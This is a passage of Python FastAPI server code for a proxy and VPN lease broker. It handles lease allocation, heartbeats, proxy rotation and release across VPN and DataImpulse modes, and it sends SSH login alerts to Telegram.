                            if len(pool) > 1 and prev_g and prev_g != chosen_gw_url and (prev_rec or {}).get("mode") != "dataimpulse" and prev_g != "hybrid:dataimpulse":
                                old_cross_gw.append((old_lid, prev_g))
                    need_di = max(0, count - got)
                    do_mixed = bool(
                        need_di > 0
                        and hyb_enabled
                        and hybrid_cfg.get("proxies")
                        and not _hybrid_quota_exceeded_locked()
                    )
                    if do_mixed:
                        di_proxies = [_mint_hybrid_slot_proxy(hybrid_cfg["proxies"], i) for i in range(need_di)]
                        all_proxies = vpn_proxies + di_proxies
                        active_broker_leases[new_lid] = {
                            "owner": eff_owner,
                            "vps_id": vps_id,
                            "count": got + need_di,
                            "vpn_count": got,
                            "di_slots": di_proxies,
                            "slots": all_proxies,
                            "expires_at": exp_at,
                            "created_at": now_c,
                            "gw_url": chosen_gw_url,
                            "mode": "hybrid",
                            "last_tx": 0,
                            "last_rx": 0,
                        }
                        resp_out: dict[str, object] = {
                            "lease_id": new_lid,
                            "proxies": all_proxies,
                            "slot_modes": (["vpn"] * got) + (["dataimpulse"] * need_di),
                            "mode": "hybrid",
                            "metered": True,
                            "expires_at": exp_at,
                        }
                    else:
                        active_broker_leases[new_lid] = {
                            "owner": eff_owner,
                            "vps_id": vps_id,
                            "count": got,
                            "vpn_count": got,
                            "expires_at": exp_at,
                            "created_at": now_c,
                            "gw_url": chosen_gw_url,
                            "mode": "vpn",
                        }
                        resp_out = {
                            **gw_resp,
                            "lease_id": new_lid,
                            "proxies": vpn_proxies,
                            "slot_modes": ["vpn"] * got,
                            "mode": "vpn",
                            "metered": False,
                            "expires_at": exp_at,
                        }
                    if int(_gw_cap_cache.get("max_slots") or 0) > 0:
                        _update_gw_cap_locked(
                            int(_gw_cap_cache["max_slots"]),
                            max(int(_gw_cap_cache.get("active_slots") or 0), sum(_lease_vpn_count(v) for v in active_broker_leases.values() if v.get("mode") != "dataimpulse")),
                            now_c,
                        )
                    _save_broker_leases_locked(force=True)
                for old_lid, prev_g in old_cross_gw:
                    tu, tt = _lookup_gw_creds(prev_g)
                    with contextlib.suppress(Exception):
                        await _gw_http_call("POST", "/release", {"lease_id": old_lid}, timeout_s=10.0, gw_url_override=tu, gw_tok_override=tt)
                return JSONResponse(status_code=200, content=resp_out)

            if hyb_enabled and status in (409, 502, 503):
                if await request.is_disconnected():
                    return JSONResponse(status_code=499, content={"ok": False, "error": "client disconnected"})
                u_now_h = await db.get_user(eff_owner)
                if eff_owner != resolved_user and not is_own:
                    exp_now_h = float((u_now_h or {}).get("expires_at") or 0.0)
                    if u_now_h is None or str(u_now_h.get("status") or "") != "active" or (exp_now_h > 0 and exp_now_h <= time.time()):
                        raise HTTPException(status_code=403, detail="Account suspended or expired")
                old_vpn_to_rel: list[tuple[str, str]] = []
                async with broker_lock:
                    if reserved_vpn > 0:
                        pending_vpn_slots[0] = max(0, pending_vpn_slots[0] - reserved_vpn)
                        reserved_vpn = 0
                    if not hybrid_cfg.get("enabled") or not hybrid_cfg.get("proxies"):
                        return JSONResponse(status_code=status, content=gw_resp)
                    if _hybrid_quota_exceeded_locked():
                        hyb_max_vpn_now = int(hybrid_cfg.get("max_vpn_slots") or 0)
                        proxy_pins_now = set(hybrid_cfg.get("proxy_only_vps") or [])
                        if hyb_max_vpn_now < 0 or (vps_id in proxy_pins_now) or _proxy_only_no_gw(pool):
                            return JSONResponse(
                                status_code=403,
                                content={
                                    "ok": False,
                                    "error": "Hybrid DataImpulse quota limit reached",
                                    "error_code": "quota_exceeded",
                                },
                            )
                        if replace_flag and status in (404, 409, 503):
                            for old_lid in [
                                k for k, v in active_broker_leases.items()
                                if v.get("owner") == eff_owner and v.get("vps_id") == vps_id
                            ]:
                                _pop_broker_lease_locked(old_lid)
                            _save_broker_leases_locked()
                        return JSONResponse(status_code=status, content=gw_resp)
                    di_lid = f"di_{secrets.token_hex(10)}"
                    di_proxies = [_mint_hybrid_slot_proxy(hybrid_cfg["proxies"], i) for i in range(count)]
                    now_c = time.time()
                    di_exp = now_c + float(ttl_s)
                    if replace_flag:
                        for old_lid in [
                            k for k, v in active_broker_leases.items()
                            if v.get("owner") == eff_owner and v.get("vps_id") == vps_id
                        ]:
                            prev_rec = _pop_broker_lease_locked(old_lid)
                            if prev_rec and prev_rec.get("mode") != "dataimpulse":
                                old_vpn_to_rel.append((old_lid, str(prev_rec.get("gw_url") or "")))
                    active_broker_leases[di_lid] = {
                        "owner": eff_owner,
                        "vps_id": vps_id,
                        "count": len(di_proxies),
                        "vpn_count": 0,
                        "di_slots": di_proxies,
                        "expires_at": di_exp,
                        "created_at": now_c,
                        "gw_url": "hybrid:dataimpulse",
                        "mode": "dataimpulse",
                        "slots": di_proxies,
                        "last_tx": 0,
                        "last_rx": 0,
                    }
                    _save_broker_leases_locked(force=True)
                for old_lid, prev_g in old_vpn_to_rel:
                    tu, tt = _lookup_gw_creds(prev_g) if prev_g else ("", "")
                    with contextlib.suppress(Exception):
                        await _gw_http_call(
                            "POST", "/release", {"lease_id": old_lid}, timeout_s=10.0, retries=1,
                            gw_url_override=(tu if len(pool) > 1 and tu else ""),
                            gw_tok_override=(tt if len(pool) > 1 and tu else ""),
                        )
                return JSONResponse(
                    status_code=200,
                    content={
                        "lease_id": di_lid,
                        "proxies": di_proxies,
                        "slot_modes": ["dataimpulse"] * len(di_proxies),
                        "expires_at": di_exp,
                        "mode": "dataimpulse",
                        "metered": True,
                    },
                )

            if replace_flag and status in (404, 409, 503):
                async with broker_lock:
                    stale_lids = [
                        k for k, v in active_broker_leases.items()
                        if v.get("owner") == eff_owner and v.get("vps_id") == vps_id
                    ]
                    for old_lid in stale_lids:
                        _pop_broker_lease_locked(old_lid)
                    if stale_lids:
                        _save_broker_leases_locked()
            return JSONResponse(status_code=status, content=gw_resp)
        finally:
            if reserved_pending or reserved_vpn > 0:
                async with broker_lock:
                    if reserved_vpn > 0:
                        pending_vpn_slots[0] = max(0, pending_vpn_slots[0] - reserved_vpn)
                    if reserved_pending:
                        cur_p = int(pending_broker_slots.get(eff_owner) or 0)
                        if cur_p <= count:
                            pending_broker_slots.pop(eff_owner, None)
                        else:
                            pending_broker_slots[eff_owner] = cur_p - count

    @app.post("/api/v1/agent/vpn/heartbeat")
    async def agent_vpn_heartbeat(request: Request, vps_id: str = Depends(require_agent_auth)):
        try:
            body = await request.json()
        except Exception as exc:
            raise HTTPException(status_code=400, detail="Invalid JSON body") from exc
        if not isinstance(body, dict) or not str(body.get("lease_id") or "").strip():
            raise HTTPException(status_code=400, detail="lease_id required")
        lid = str(body["lease_id"]).strip()
        eff_owner, _ = await _broker_owner_and_user(vps_id)
        err_resp = await _verify_or_reconcile_broker_lease(lid, eff_owner, vps_id)
        if err_resp is not None:
            if err_resp.status_code == 404 and (body.get("traffic_total") or body.get("traffic_delta")):
                async with broker_lock:
                    alerts_404 = _record_lease_traffic_locked(lid, vps_id, body, rec=None)
                await _fire_tg_alerts(alerts_404)
            return err_resp
        rec_cur = active_broker_leases.get(lid) or {}
        mode_cur = str(rec_cur.get("mode") or "vpn")
        if mode_cur == "dataimpulse" or lid.startswith("di_"):
            alerts_hb: list[str] = []
            is_own_proxy = False
            async with broker_lock:
                rec2 = active_broker_leases.get(lid)
                alerts_hb = _record_lease_traffic_locked(lid, vps_id, body, rec=rec2)
                is_own_proxy = bool(rec2 and (rec2.get("own_proxy") or lid.startswith("di_vip_")))
                if rec2 is None:
                    res_404 = JSONResponse(status_code=404, content={"ok": False, "error": "lease closed"})
                    quota_hit = False
                    new_exp = 0.0
                elif (not is_own_proxy) and _hybrid_quota_exceeded_locked():
                    _pop_broker_lease_locked(lid)
                    _save_broker_leases_locked()
                    res_404 = None
                    quota_hit = True
                    new_exp = 0.0
                else:
                    res_404 = None
                    quota_hit = False
                    raw_ttl = body.get("ttl_s", 420)
                    try:
                        hb_ttl = max(30, min(3600, int(raw_ttl)))
                    except (TypeError, ValueError):
                        hb_ttl = 420
                    new_exp = time.time() + float(hb_ttl)
                    rec2["expires_at"] = new_exp
                    _save_broker_leases_locked()
            await _fire_tg_alerts(alerts_hb)
            if res_404 is not None:
                return res_404
            if quota_hit:
                return JSONResponse(
                    status_code=403,
                    content={
                        "ok": False,
                        "error": "Hybrid DataImpulse quota limit reached",
                        "error_code": "quota_exceeded",
                    },
                )
            pool_hb = _resolve_gw_pool()
            now_hb = time.time()
            if (not is_own_proxy) and pool_hb and abs(now_hb - float(_gw_cap_cache.get("updated_at") or 0.0)) >= 15.0:
                await _refresh_gw_cap(pool_hb, timeout_s=3.0)
            promote = False
            async with broker_lock:
                rec_p = active_broker_leases.get(lid)
                if rec_p is not None and pool_hb and not (rec_p.get("own_proxy") or lid.startswith("di_vip_")):
                    promote = _should_promote_to_vpn_locked(rec_p, time.time())
            resp_di: dict[str, object] = {"ok": True, "expires_at": new_exp, "mode": "dataimpulse"}
            if is_own_proxy:
                resp_di["own_proxy"] = True
            if promote:
                resp_di["promote_to_vpn"] = True
            return JSONResponse(status_code=200, content=resp_di)

        if mode_cur == "hybrid":
            alerts_hyb: list[str] = []
            rec_gw_hyb = ""
            quota_hit_h = False
            missing_h = False
            async with broker_lock:
                rec2 = active_broker_leases.get(lid)
                alerts_hyb = _record_lease_traffic_locked(lid, vps_id, body, rec=rec2)
                if rec2 is None:
                    missing_h = True
                elif _hybrid_quota_exceeded_locked():
                    popped_h = _pop_broker_lease_locked(lid)
                    rec_gw_hyb = str((popped_h or {}).get("gw_url") or "")
                    _save_broker_leases_locked()
                    quota_hit_h = True
                else:
                    rec_gw_hyb = str(rec2.get("gw_url") or "")
            await _fire_tg_alerts(alerts_hyb)
            if missing_h:
                return JSONResponse(status_code=404, content={"ok": False, "error": "lease closed"})
            if quota_hit_h:
                with contextlib.suppress(Exception):
                    if len(_resolve_gw_pool()) > 1 and rec_gw_hyb:
                        tu, tt = _lookup_gw_creds(rec_gw_hyb)
                        await _gw_http_call("POST", "/release", {"lease_id": lid}, timeout_s=10.0, gw_url_override=tu, gw_tok_override=tt)
                    else:
                        await _gw_http_call("POST", "/release", {"lease_id": lid}, timeout_s=10.0)
                return JSONResponse(
                    status_code=403,
                    content={
                        "ok": False,
                        "error": "Hybrid DataImpulse quota limit reached",
                        "error_code": "quota_exceeded",
                    },
                )
            gw_body = {k: v for k, v in body.items() if k not in ("traffic_total", "traffic_delta")}
            pool_hb = _resolve_gw_pool()
            if len(pool_hb) > 1 and rec_gw_hyb:
                tu, tt = _lookup_gw_creds(rec_gw_hyb)
                status, gw_resp = await _gw_http_call("POST", "/heartbeat", gw_body, timeout_s=30.0, gw_url_override=tu, gw_tok_override=tt)
            else:
                status, gw_resp = await _gw_http_call("POST", "/heartbeat", gw_body, timeout_s=30.0)
            if status == 404:
                async with broker_lock:
                    _pop_broker_lease_locked(lid)
                    _save_broker_leases_locked()
                return JSONResponse(status_code=status, content=gw_resp)
            if 200 <= status < 300:
                now_hb = time.time()
                if pool_hb and abs(now_hb - float(_gw_cap_cache.get("updated_at") or 0.0)) >= 15.0:
                    await _refresh_gw_cap(pool_hb, timeout_s=3.0)
                promote = False
                di_slots_h: list[str] = []
                vpn_alive_h = [str(p) for p in gw_resp["proxies"] if p] if (isinstance(gw_resp, dict) and isinstance(gw_resp.get("proxies"), list)) else None
                vpn_dead_h = [str(p) for p in (gw_resp.get("dead_proxies") or []) if p] if (isinstance(gw_resp, dict) and isinstance(gw_resp.get("dead_proxies"), list)) else []
                async with broker_lock:
                    rec2 = active_broker_leases.get(lid)
                    if rec2 is not None:
                        if isinstance(gw_resp, dict) and gw_resp.get("expires_at"):
                            rec2["expires_at"] = float(gw_resp["expires_at"])
                        di_slots_h = [str(p) for p in (rec2.get("di_slots") or []) if p]
                        if vpn_alive_h is not None:
                            rec2["slots"] = list(dict.fromkeys(vpn_alive_h + vpn_dead_h + di_slots_h))
                        _save_broker_leases_locked()
                        if pool_hb:
                            promote = _should_promote_to_vpn_locked(rec2, time.time())
                out_h = {**(gw_resp if isinstance(gw_resp, dict) else {"ok": True}), "mode": "hybrid"}
                if vpn_alive_h is not None:
                    out_h["proxies"] = vpn_alive_h + di_slots_h
                    out_h["dead_proxies"] = vpn_dead_h
                    out_h["active_proxies"] = len(vpn_alive_h) + len(di_slots_h)
                    out_h["count"] = int(gw_resp.get("count") or (len(vpn_alive_h) + len(vpn_dead_h))) + len(di_slots_h)
                if promote:
                    out_h["promote_to_vpn"] = True
                return JSONResponse(status_code=status, content=out_h)
            return JSONResponse(status_code=status, content=gw_resp)

        rec_gw = str(rec_cur.get("gw_url") or "")
        if len(_resolve_gw_pool()) > 1 and rec_gw:
            tu, tt = _lookup_gw_creds(rec_gw)
            status, gw_resp = await _gw_http_call("POST", "/heartbeat", body, timeout_s=30.0, gw_url_override=tu, gw_tok_override=tt)
        else:
            status, gw_resp = await _gw_http_call("POST", "/heartbeat", body, timeout_s=30.0)
        async with broker_lock:
            rec2 = active_broker_leases.get(lid)
            if _is_dead_lease_404(status, gw_resp):
                _pop_broker_lease_locked(lid)
                _save_broker_leases_locked()
            elif rec2 is not None and 200 <= status < 300 and gw_resp.get("expires_at"):
                rec2["expires_at"] = float(gw_resp["expires_at"])
                _save_broker_leases_locked()
        return JSONResponse(status_code=status, content=gw_resp)

    def _is_dead_lease_404(status: int, gw_resp) -> bool:
        """Return True iff Gateway 404 explicitly indicates a missing/dead lease rather than a proxy error."""
        if status != 404 or not isinstance(gw_resp, dict):
            return False
        err_low = str(gw_resp.get("error") or gw_resp.get("detail") or "").lower()
        return ("lease" in err_low) and ("unknown proxy" not in err_low)

    @app.post("/api/v1/agent/vpn/rotate")
    async def agent_vpn_rotate(request: Request, vps_id: str = Depends(require_agent_auth)):
        try:
            body = await request.json()
        except Exception as exc:
            raise HTTPException(status_code=400, detail="Invalid JSON body") from exc
        if not isinstance(body, dict) or not str(body.get("lease_id") or "").strip():
            raise HTTPException(status_code=400, detail="lease_id required")
        lid = str(body["lease_id"]).strip()
        eff_owner, _ = await _broker_owner_and_user(vps_id)
        err_resp = await _verify_or_reconcile_broker_lease(lid, eff_owner, vps_id)
        if err_resp is not None:
            if err_resp.status_code == 404 and (body.get("traffic_total") or body.get("traffic_delta")):
                async with broker_lock:
                    alerts_404 = _record_lease_traffic_locked(lid, vps_id, body, rec=None)
                await _fire_tg_alerts(alerts_404)
            return err_resp
        rec_cur = active_broker_leases.get(lid) or {}
        mode_cur = str(rec_cur.get("mode") or "vpn")
        if mode_cur == "dataimpulse" or lid.startswith("di_"):
            vp_cfg_r = (await db.get_user_proxy_cfg(eff_owner)) if (rec_cur.get("own_proxy") or lid.startswith("di_vip_")) else None
            alerts_r: list[str] = []
            resp_r: JSONResponse | None = None
            async with broker_lock:
                rec2 = active_broker_leases.get(lid)
                alerts_r = _record_lease_traffic_locked(lid, vps_id, body, rec=rec2)
                is_own_proxy = bool(rec2 and (rec2.get("own_proxy") or lid.startswith("di_vip_")))
                src_proxies = (vp_cfg_r or {}).get("proxies") if is_own_proxy else hybrid_cfg.get("proxies")
                if rec2 is None:
                    resp_r = JSONResponse(status_code=404, content={"ok": False, "error": "lease closed"})
                elif (not is_own_proxy) and _hybrid_quota_exceeded_locked():
                    _pop_broker_lease_locked(lid)
                    _save_broker_leases_locked()
                    resp_r = JSONResponse(
                        status_code=403,
                        content={
                            "ok": False,
                            "error": "Hybrid DataImpulse quota limit reached",
                            "error_code": "quota_exceeded",
                        },
                    )
                elif not src_proxies:
                    err_px = "VIP BYOP proxies not configured" if is_own_proxy else "Hybrid DataImpulse proxies not configured"
                    resp_r = JSONResponse(status_code=503, content={"ok": False, "error": err_px})
                else:
                    old_px = str(body.get("proxy") or "").strip()
                    slots_l = list(rec2.get("slots") or [])
                    rot_target = old_px if old_px else (slots_l[0] if slots_l else "")
                    if is_own_proxy:
                        new_px = _mint_hybrid_slot_proxy(
                            src_proxies,
                            region_mode=(vp_cfg_r or {}).get("region_mode"),
                            protocol=(vp_cfg_r or {}).get("protocol"),
                            track_stats=False,
                            avoid=rot_target,
                        )
                    else:
                        if rot_target:
                            _record_tprx_rotation(
                                rot_target,
                                reason=str(body.get("reason") or ""),
                                error=str(body.get("error") or ""),
                                status_code=body.get("status_code"),
                            )
                        new_px = _mint_hybrid_slot_proxy(src_proxies, avoid=rot_target)
                    if old_px and old_px in slots_l:
                        slots_l[slots_l.index(old_px)] = new_px
                    elif slots_l:
                        slots_l[0] = new_px
                    else:
                        slots_l = [new_px]
                    rec2["slots"] = slots_l
                    rec2["di_slots"] = list(slots_l)
                    new_exp = time.time() + 420.0
                    rec2["expires_at"] = new_exp
                    _save_broker_leases_locked()
                    rot_payload: dict[str, object] = {"ok": True, "proxy": new_px, "expires_at": new_exp, "mode": "dataimpulse"}
                    if is_own_proxy:
                        rot_payload["own_proxy"] = True
                    resp_r = JSONResponse(status_code=200, content=rot_payload)
            await _fire_tg_alerts(alerts_r)
            return resp_r

        if mode_cur == "hybrid":
            old_px = str(body.get("proxy") or "").strip()
            alerts_hr: list[str] = []
            resp_hr: JSONResponse | None = None
            rel_gw_url = ""
            rec_gw_h = ""
            async with broker_lock:
                rec2 = active_broker_leases.get(lid)
                alerts_hr = _record_lease_traffic_locked(lid, vps_id, body, rec=rec2)
                if rec2 is None:
                    resp_hr = JSONResponse(status_code=404, content={"ok": False, "error": "lease closed"})
                else:
                    rec_gw_h = str(rec2.get("gw_url") or "")
                    di_slots = list(rec2.get("di_slots") or [])
                    if old_px and old_px in di_slots:
                        if _hybrid_quota_exceeded_locked():
                            _pop_broker_lease_locked(lid)
                            _save_broker_leases_locked()
                            rel_gw_url = rec_gw_h
                            resp_hr = JSONResponse(
                                status_code=403,
                                content={
                                    "ok": False,
                                    "error": "Hybrid DataImpulse quota limit reached",
                                    "error_code": "quota_exceeded",
                                },
                            )
                        elif not hybrid_cfg.get("proxies"):
                            resp_hr = JSONResponse(status_code=503, content={"ok": False, "error": "Hybrid DataImpulse proxies not configured"})
                        else:
                            _record_tprx_rotation(
                                old_px,
                                reason=str(body.get("reason") or ""),
                                error=str(body.get("error") or ""),
                                status_code=body.get("status_code"),
                            )
                            new_px = _mint_hybrid_slot_proxy(hybrid_cfg["proxies"], avoid=old_px)
                            di_slots[di_slots.index(old_px)] = new_px
                            slots_l = list(rec2.get("slots") or [])
                            if old_px in slots_l:
                                slots_l[slots_l.index(old_px)] = new_px
                            rec2["di_slots"] = di_slots
                            rec2["slots"] = slots_l
                            exp_h = max(float(rec2.get("expires_at") or 0.0), time.time() + 420.0)
                            rec2["expires_at"] = exp_h
                            _save_broker_leases_locked()
                            resp_hr = JSONResponse(
                                status_code=200,
                                content={"ok": True, "proxy": new_px, "expires_at": exp_h, "mode": "hybrid", "slot_mode": "dataimpulse"},
                            )
                    else:
                        di_set = set(di_slots)
                        tracked_slots = [s for s in (rec2.get("slots") or []) if isinstance(s, str) and s]
                        vpn_slots = [s for s in tracked_slots if s not in di_set]
                        looks_like_di = (";sessid." in old_px) or ("__s." in old_px) or ("-session-" in old_px)
                        if not looks_like_di and old_px:
                            try:
                                op = urlparse(old_px)
                                o_hp = ((op.hostname or "").lower(), op.port)
                            except Exception:
                                o_hp = ("", None)
                            if o_hp[0]:
                                for hp_u in (hybrid_cfg.get("proxies") or []):
                                    try:
                                        hp = urlparse(hp_u)
                                        if (hp.hostname or "").lower() == o_hp[0] and hp.port == o_hp[1]:
                                            looks_like_di = True
                                            break
                                    except Exception:
                                        continue
                        if (not old_px) or looks_like_di or (tracked_slots and old_px not in vpn_slots):
                            resp_hr = JSONResponse(
                                status_code=404,
                                content={"ok": False, "error": "unknown proxy in lease"},
                            )
            await _fire_tg_alerts(alerts_hr)
            if rel_gw_url or (resp_hr is not None and resp_hr.status_code == 403):
                with contextlib.suppress(Exception):
                    if len(_resolve_gw_pool()) > 1 and rel_gw_url:
                        tu, tt = _lookup_gw_creds(rel_gw_url)
                        await _gw_http_call("POST", "/release", {"lease_id": lid}, timeout_s=10.0, gw_url_override=tu, gw_tok_override=tt)
                    else:
                        await _gw_http_call("POST", "/release", {"lease_id": lid}, timeout_s=10.0)
            if resp_hr is not None:
                return resp_hr
            gw_body = {k: v for k, v in body.items() if k not in ("traffic_total", "traffic_delta")}
            if len(_resolve_gw_pool()) > 1 and rec_gw_h:
                tu, tt = _lookup_gw_creds(rec_gw_h)
                status, gw_resp = await _gw_http_call("POST", "/rotate", gw_body, timeout_s=120.0, retries=1, gw_url_override=tu, gw_tok_override=tt)
            else:
                status, gw_resp = await _gw_http_call("POST", "/rotate", gw_body, timeout_s=120.0, retries=1)
            async with broker_lock:
                rec2 = active_broker_leases.get(lid)
                if _is_dead_lease_404(status, gw_resp):
                    _pop_broker_lease_locked(lid)
                    _save_broker_leases_locked()
                elif rec2 is not None and 200 <= status < 300 and isinstance(gw_resp, dict):
                    if gw_resp.get("expires_at"):
                        rec2["expires_at"] = float(gw_resp["expires_at"])
                    new_vpn_px = str(gw_resp.get("proxy") or "").strip()
                    if old_px and new_vpn_px and isinstance(rec2.get("slots"), list) and old_px in rec2["slots"]:
                        slots_l = list(rec2["slots"])
                        slots_l[slots_l.index(old_px)] = new_vpn_px
                        rec2["slots"] = slots_l
                    _save_broker_leases_locked()
            return JSONResponse(status_code=status, content=gw_resp)

        rec_gw = str(rec_cur.get("gw_url") or "")
        if len(_resolve_gw_pool()) > 1 and rec_gw:
            tu, tt = _lookup_gw_creds(rec_gw)
            status, gw_resp = await _gw_http_call("POST", "/rotate", body, timeout_s=120.0, retries=1, gw_url_override=tu, gw_tok_override=tt)
        else:
            status, gw_resp = await _gw_http_call("POST", "/rotate", body, timeout_s=120.0, retries=1)
        async with broker_lock:
            rec2 = active_broker_leases.get(lid)
            if _is_dead_lease_404(status, gw_resp):
                _pop_broker_lease_locked(lid)
                _save_broker_leases_locked()
            elif rec2 is not None and 200 <= status < 300 and gw_resp.get("expires_at"):
                rec2["expires_at"] = float(gw_resp["expires_at"])
                _save_broker_leases_locked()
        return JSONResponse(status_code=status, content=gw_resp)

    @app.post("/api/v1/agent/vpn/release")
    async def agent_vpn_release(request: Request, vps_id: str = Depends(require_agent_auth)):
        try:
            body = await request.json()
        except Exception as exc:
            raise HTTPException(status_code=400, detail="Invalid JSON body") from exc
        if not isinstance(body, dict):
            raise HTTPException(status_code=400, detail="JSON object required")
        lid = str(body.get("lease_id") or "").strip()
        if not lid:
            if body.get("all"):
                rel_n = await _release_broker_leases(vps_id=vps_id)
                async with broker_lock:
                    _gw_cap_cache["updated_at"] = 0.0
                return JSONResponse(status_code=200, content={"ok": True, "released": rel_n})
            raise HTTPException(status_code=400, detail="lease_id required")
        eff_owner = await db.get_node_owner(vps_id) or resolved_user
        err_resp = await _verify_or_reconcile_broker_lease(lid, eff_owner, vps_id, pop=False)
        if err_resp is not None:
            if err_resp.status_code == 404 and (body.get("traffic_total") or body.get("traffic_delta")):
                async with broker_lock:
                    alerts_404 = _record_lease_traffic_locked(lid, vps_id, body, rec=None)
                await _fire_tg_alerts(alerts_404)
            return err_resp
        rec_cur = active_broker_leases.get(lid) or {}
        mode_cur = str(rec_cur.get("mode") or "vpn")
        if mode_cur == "dataimpulse" or lid.startswith("di_"):
            async with broker_lock:
                rec2 = active_broker_leases.get(lid)
                alerts_rel = _record_lease_traffic_locked(lid, vps_id, body, rec=rec2)
                popped = _pop_broker_lease_locked(lid)
                if popped is not None:
                    _save_broker_leases_locked(force=True)
            await _fire_tg_alerts(alerts_rel)
            return JSONResponse(status_code=200, content={"ok": True, "released": int((popped or {}).get("count") or 0), "mode": "dataimpulse"})
        alerts_hrel: list[str] = []
        if mode_cur == "hybrid":
            async with broker_lock:
                alerts_hrel = _record_lease_traffic_locked(lid, vps_id, body, rec=active_broker_leases.get(lid))
            await _fire_tg_alerts(alerts_hrel)
        rec_gw = str(rec_cur.get("gw_url") or "")
        gw_body = {"lease_id": lid} if mode_cur == "hybrid" else body
        if len(_resolve_gw_pool()) > 1 and rec_gw:
            tu, tt = _lookup_gw_creds(rec_gw)
            status, gw_resp = await _gw_http_call("POST", "/release", gw_body, timeout_s=30.0, gw_url_override=tu, gw_tok_override=tt)
        else:
            status, gw_resp = await _gw_http_call("POST", "/release", gw_body, timeout_s=30.0)
        if 200 <= status < 300 or status == 404:
            async with broker_lock:
                if _pop_broker_lease_locked(lid) is not None:
                    _gw_cap_cache["updated_at"] = 0.0
                    _save_broker_leases_locked(force=True)
        if mode_cur == "hybrid" and 200 <= status < 300 and isinstance(gw_resp, dict):
            return JSONResponse(status_code=status, content={**gw_resp, "mode": "hybrid"})
        return JSONResponse(status_code=status, content=gw_resp)

    async def _send_tg_html(text: str) -> bool:
        custom_tg = getattr(app.state, "tg_send_html", None)
        if custom_tg is not None:
            return bool(await custom_tg(text))
        if not resolved_tg_tok or not resolved_tg_chat:
            return False

        def _post() -> bool:
            payload = json.dumps({
                "chat_id": resolved_tg_chat,
                "text": text,
                "parse_mode": "HTML",
            }).encode("utf-8")
            req = urllib.request.Request(
                f"https://api.telegram.org/bot{resolved_tg_tok}/sendMessage",
                data=payload,
                headers={"Content-Type": "application/json"},
                method="POST",
            )
            try:
                with urllib.request.urlopen(req, timeout=6.0) as resp:
                    return 200 <= int(getattr(resp, "status", 200)) < 300
            except Exception:
                return False

        return await asyncio.to_thread(_post)

    @app.post("/api/v1/agent/login-alert")
    async def agent_login_alert(body: AgentLoginAlertBody, vps_id: str = Depends(require_agent_auth)):
        login_alert_limiter.check(vps_id)
        login_alert_limiter.record_fail(vps_id)
        owner_user = await db.get_node_owner(vps_id) or resolved_user
        u_name = (body.user or "unknown").strip() or "unknown"
        tty = (body.tty or "pts").strip() or "pts"
        rhost = (body.rhost or "").strip()
        srv_ip = (body.server_ip or "unknown").strip() or "unknown"
        srv_name = (body.server_name or vps_id).strip() or vps_id
        geo = (body.geo or "").strip()
        login_t = (body.login_time or time.strftime("%d/%m/%Y %H:%M:%S UTC", time.gmtime())).strip()

        if rhost and rhost not in ("localhost", "127.0.0.1", "::1"):
            title = "🚨 <b>SECURITY ALERT: SSH LOGIN</b>"
            src_lines = [f"🌐 <b>Remote IP</b>: <code>{html.escape(rhost)}</code>"]
            if geo:
                src_lines.append(f"🏢 <b>Lokasi / ISP</b>: <code>{html.escape(geo)}</code>")
            src_lines.append(f"📟 <b>Terminal</b>: <code>{html.escape(tty)}</code>")
        else:
            title = "⚠️ <b>SECURITY ALERT: CONSOLE / VNC LOGIN</b>"
            src_lines = [
                "🖥️ <b>Akses</b>: <code>Web Console / VNC / TTY</code>",
                f"📟 <b>Terminal</b>: <code>{html.escape(tty)}</code>",
            ]

        text = "\n".join([
            title,
            "━━━━━━━━━━━━━━━━━━",
            f"🏷️ <b>Tenant</b>: <code>{html.escape(owner_user)}</code> | <b>VPS</b>: <code>{html.escape(vps_id)}</code>",
            f"📍 <b>Server</b>: <code>{html.escape(srv_ip)}</code> (<code>{html.escape(srv_name)}</code>)",
            f"👤 <b>User</b>: <code>{html.escape(u_name)}</code>",
            *src_lines,
            f"⏰ <b>Waktu</b>: <code>{html.escape(login_t)}</code>",
            "━━━━━━━━━━━━━━━━━━",
        ])
        sent = await _send_tg_html(text)
        return {"ok": True, "sent": sent}

    @app.post("/api/v1/agent/file-rpc/{req_id}")
    async def agent_upload_file_rpc(req_id: str, request: Request, vps_id: str = Depends(require_agent_auth)):
        entry = pending_file_rpcs.get(req_id)
        if entry is None:
            raise HTTPException(status_code=404, detail="Unknown or expired file RPC")
        expected_vid, fut = entry
        if expected_vid != vps_id:
            raise HTTPException(status_code=403, detail="Forbidden")
        if fut.done():
            return {"ok": True}
        ctype = (request.headers.get("content-type") or "").lower()
        chunks: list[bytes] = []
        total_rx = 0
        async for chunk in request.stream():
            total_rx += len(chunk)
            if total_rx > 20 * 1024 * 1024:
                if not fut.done():
                    fut.set_exception(RuntimeError("Agent response exceeds 20MB limit"))
                raise HTTPException(status_code=413, detail="File exceeds 20MB limit")
            chunks.append(chunk)
        body = b"".join(chunks)
        if fut.done():
            return {"ok": True}
        if "application/json" in ctype:
            err_msg = "file fetch failed"
            try:
                err_msg = str(json.loads(body.decode("utf-8")).get("error") or err_msg)
            except Exception:
                pass
            if not fut.done():
                if "not found" in err_msg.lower():
                    fut.set_exception(FileNotFoundError(err_msg))
                else:
                    fut.set_exception(RuntimeError(err_msg))
            return {"ok": True}
        if not fut.done():
            fut.set_result(body)
        return {"ok": True}

    @app.post("/api/v1/agent/do-rpc/{req_id}")
    async def agent_upload_do_rpc(req_id: str, request: Request, vps_id: str = Depends(require_agent_auth)):
        entry = pending_do_rpcs.get(req_id)
        if entry is None:
            raise HTTPException(status_code=404, detail="Unknown or expired DO RPC")
        expected_vid, fut = entry
        if expected_vid != vps_id:
            raise HTTPException(status_code=403, detail="Forbidden")
        if fut.done():
            return {"ok": True}
        chunks: list[bytes] = []
        total_rx = 0
        async for chunk in request.stream():
            total_rx += len(chunk)
            if total_rx > 2 * 1024 * 1024:
                if not fut.done():
                    fut.set_result((502, {"message": "Relay response exceeds 2MB limit"}))
                raise HTTPException(status_code=413, detail="Response exceeds 2MB limit")
            chunks.append(chunk)
        body_raw = b"".join(chunks)
        if fut.done():
            return {"ok": True}
        try:
            obj = json.loads(body_raw.decode("utf-8"))
        except Exception:
            fut.set_result((502, {"message": "Invalid JSON from relay"}))
            return {"ok": True}
        if not isinstance(obj, dict):
            fut.set_result((502, {"message": "Invalid relay payload"}))
            return {"ok": True}
        st_code = int(obj.get("status") or 502)
        d_obj = obj.get("data")
        fut.set_result((st_code, d_obj if isinstance(d_obj, dict) else {}))
        return {"ok": True}

    @app.get("/api/v1/vps/provision/{vps_id}/logs", dependencies=[Depends(require_owner_auth)])
    async def get_provision_logs(vps_id: str):
